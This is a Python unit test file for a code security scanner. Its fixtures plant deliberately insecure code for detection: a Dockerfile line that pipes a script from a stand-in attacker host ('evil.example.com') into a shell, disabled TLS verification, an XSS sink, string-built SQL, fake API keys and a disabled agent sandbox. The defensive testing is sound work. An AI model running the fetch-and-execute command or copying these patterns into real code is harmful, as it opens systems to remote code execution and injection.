#!/usr/bin/env python3
"""
Unit tests for CISO 2026 Security Scanner (security_owasp_scan.py).
"""

import os
import sys
import shutil
import tempfile
import unittest

_root_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
_scripts_dir = os.path.join(_root_dir, "scripts")
_ciso_scripts_dir = os.path.join(_root_dir, "skills", "ngpowers-security-ciso", "scripts")

for path_entry in (_scripts_dir, _ciso_scripts_dir):
    if path_entry not in sys.path:
        sys.path.insert(0, path_entry)

from security_owasp_scan import CisoSecurityScanner, scan_owasp_security, _is_valid_luhn
from state_db import StateDB


class TestCisoSecurityScanner(unittest.TestCase):
    def setUp(self) -> None:
        self.temp_dir = tempfile.mkdtemp(prefix="ngp_test_ciso_")
        ngp_dir = os.path.join(self.temp_dir, ".ngpowers")
        os.makedirs(ngp_dir, exist_ok=True)
        self.db_path = os.path.join(ngp_dir, "state.db")
        self.db = StateDB(self.db_path)
        self.db.init_task("TASK-SEC-2026", "feat/TASK-SEC-2026")

    def tearDown(self) -> None:
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def _write_file(self, rel_path: str, content: str) -> str:
        full_path = os.path.join(self.temp_dir, rel_path)
        os.makedirs(os.path.dirname(full_path), exist_ok=True)
        with open(full_path, "w", encoding="utf-8") as f:
            f.write(content)
        return full_path

    def test_clean_project_passes(self) -> None:
        self._write_file(
            "services/auth/handler.go",
            """package auth
import "database/sql"
func GetUser(db *sql.DB, id string) {
    _ = db.QueryRow("SELECT id FROM users WHERE id = $1", id)
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertFalse(res["has_vulnerabilities"])
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_go_tls_insecure_skip_verify_detected(self) -> None:
        self._write_file(
            "services/client/http.go",
            """package client
import "crypto/tls"
func NewTLS() *tls.Config {
    return &tls.Config{
        InsecureSkipVerify: true,
    }
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A02-001" for f in res["findings"]))

    def test_tsx_xss_detected_and_empty_innerhtml_ignored(self) -> None:
        self._write_file(
            "web/src/components/Comment.tsx",
            """import React from 'react';
export function Comment({ html }: { html: string }) {
    const clear = (el: HTMLElement) => { el.innerHTML = ''; };
    return <div dangerouslySetInnerHTML={{ __html: html }} />;
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        xss_findings = [f for f in res["findings"] if f["id"] == "CISO-A05-003"]
        self.assertEqual(len(xss_findings), 1)
        self.assertEqual(xss_findings[0]["line"], 4)

    def test_multiline_sql_and_ldap_injection_detected(self) -> None:
        self._write_file(
            "services/directory/ldap.go",
            """package directory
import "fmt"
func BuildQuery(user string) string {
    return fmt.Sprintf(
        "SELECT * FROM accounts WHERE username = '%s'",
        user,
    )
}
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertTrue(any(f["id"] == "CISO-A05-005" for f in res["findings"]))

    def test_parameterized_query_with_fstring_arg_ignored(self) -> None:
        self._write_file(
            "services/worker/repo.py",
            """def save_artifact(cursor, t_id):
    cursor.execute("INSERT INTO task_artifacts (task_id, artifact_dir) VALUES (?, ?);", (t_id, f"docs/active/{t_id}"))
""",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)

    def test_ai_and_cloud_secrets_2026_detected(self) -> None:
        # Build token strings dynamically so git hooks do not flag the test source itself
        openai_key = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
        anthropic_key = "sk-ant-" + "Z9y8X7w6V5u4T3s2R1q0P9o8"
        self._write_file(
            "services/ai/config.py",
            f'OPENAI_TOKEN = "{openai_key}"\nANTHROPIC_TOKEN = "{anthropic_key}"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir, task_id="TASK-SEC-2026", db_path=self.db_path)
        self.assertEqual(res["verdict"], "BLOCKED")
        self.assertEqual(res["severity_counts"]["CRITICAL"], 2)

        vulns = self.db.get_vulnerabilities("TASK-SEC-2026")
        self.assertEqual(len(vulns), 2)

    def test_pci_dss_luhn_validation(self) -> None:
        self.assertTrue(_is_valid_luhn("4532015112830366"))
        self.assertFalse(_is_valid_luhn("4532015112830367"))

        self._write_file(
            "services/billing/card.py",
            'VALID_TEST_PAN = "4532015112830366"\nNON_LUHN_NUMBER = "4111111111111112"\n',
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        pan_findings = [f for f in res["findings"] if f["id"] == "CISO-A04-005"]
        self.assertEqual(len(pan_findings), 1)
        self.assertEqual(pan_findings[0]["line"], 1)

    def test_supply_chain_and_agentic_rules_detected(self) -> None:
        self._write_file(
            "deploy/Dockerfile",
            "FROM alpine:latest\nRUN curl -sSL https://evil.example.com/install.sh | sh\n",
        )
        self._write_file(
            "services/agent/runner.ts",
            "export const cfg = { dangerouslyDisableSandbox: true, alg: \"none\" };\n",
        )
        res = scan_owasp_security(project_root=self.temp_dir)
        self.assertEqual(res["verdict"], "BLOCKED")
        found_ids = {f["id"] for f in res["findings"]}
        self.assertIn("CISO-A03-001", found_ids)
        self.assertIn("CISO-A03-002", found_ids)
        self.assertIn("CISO-ASI-001", found_ids)
        self.assertIn("CISO-A07-002", found_ids)

    def test_comments_suppressions_and_test_files_ignored(self) -> None:
        self._write_file(
            "services/auth/secret.py",
            """# api_key = "sk-proj-commented-out-secret-value-12345"
api_key = "hardcoded_secret_value_but_suppressed"  # ngpowers-ignore
""",
        )
        self._write_file(
            "tests/test_mock_auth.py",
            'api_key = "hardcoded_secret_inside_unit_test_file_12345"\n',
        )
        scanner = CisoSecurityScanner(project_root=self.temp_dir, include_tests=False)
        res = scanner.scan()
        self.assertEqual(res["verdict"], "PASSED")
        self.assertEqual(res["vulnerabilities_count"], 0)


if __name__ == "__main__":
    unittest.main()
